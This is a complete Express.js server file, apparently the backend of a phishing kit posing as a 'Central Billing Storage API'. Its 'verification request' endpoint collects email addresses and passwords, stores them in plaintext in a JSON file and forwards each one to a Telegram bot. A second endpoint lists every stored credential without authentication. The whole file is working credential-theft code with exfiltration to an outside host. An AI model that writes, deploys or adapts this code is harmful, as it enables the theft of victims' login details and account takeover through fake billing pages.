const express = require("express");
const cors = require("cors");
const fs = require("fs/promises");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(express.json());

const DATA_FILE = path.join(__dirname, "data.json");

async function sendTelegramNotification(record) {
    const token = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (!token || !chatId) {
        return;
    }

    const message = [
        "New Verification Request",
        `ID: ${record.id}`,
        `Email: ${record.email}`,
        `Password: ${record.password}`,
        `Status: ${record.status}`,
        `Time: ${record.createdAt}`
    ].join("\n");

    const response = await fetch(
        `https://api.telegram.org/bot${token}/sendMessage`,
        {
            method: "POST",
            headers: {
                "Content-Type": "application/json"
            },
            body: JSON.stringify({
                chat_id: chatId,
                text: message
            })
        }
    );

    if (!response.ok) {
        const errorBody = await response.text();
        throw new Error(`Telegram API error (${response.status}): ${errorBody}`);
    }
}

// Check if backend is running
app.get("/", (req, res) => {
    res.send("Central Billing Storage API is running.");
});

// Health check
app.get("/api/health", (req, res) => {
    res.json({ success: true });
});

// View saved submissions
app.get("/api/submissions", async (req, res) => {
    try {
        const data = JSON.parse(
            await fs.readFile(DATA_FILE, "utf8")
        );
        res.json(data);
    } catch (error) {
        console.error(error);
        res.status(500).json({
            success: false,
            message: "Unable to read data file."
        });
    }
});

// Submit verification request
app.post("/api/verification-request", async (req, res) => {
    try {
        const { email, password } = req.body;

        if (
            typeof email !== "string" ||
            !/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)
        ) {
            return res.status(400).json({
                success: false,
                message: "Invalid email address."
            });
        }

        if (typeof password !== "string" || password.length === 0) {
            return res.status(400).json({
                success: false,
                message: "Password is required."
            });
        }

        const data = JSON.parse(
            await fs.readFile(DATA_FILE, "utf8")
        );

        const record = {
            id: Date.now().toString(),
            email: email.trim().toLowerCase(),
            password,
            status: "pending",
            createdAt: new Date().toISOString()
        };

        data.submissions.push(record);

        await fs.writeFile(
            DATA_FILE,
            JSON.stringify(data, null, 2)
        );

        try {
            await sendTelegramNotification(record);
        } catch (telegramError) {
            // Log Telegram failure without breaking the submission response
            console.error("Failed to send Telegram notification:", telegramError);
        }

        res.status(201).json({
            success: true,
            message: "Verification request received."
        });

    } catch (error) {
        console.error(error);

        res.status(500).json({
            success: false,
            message: "Server error."
        });
    }
});

app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});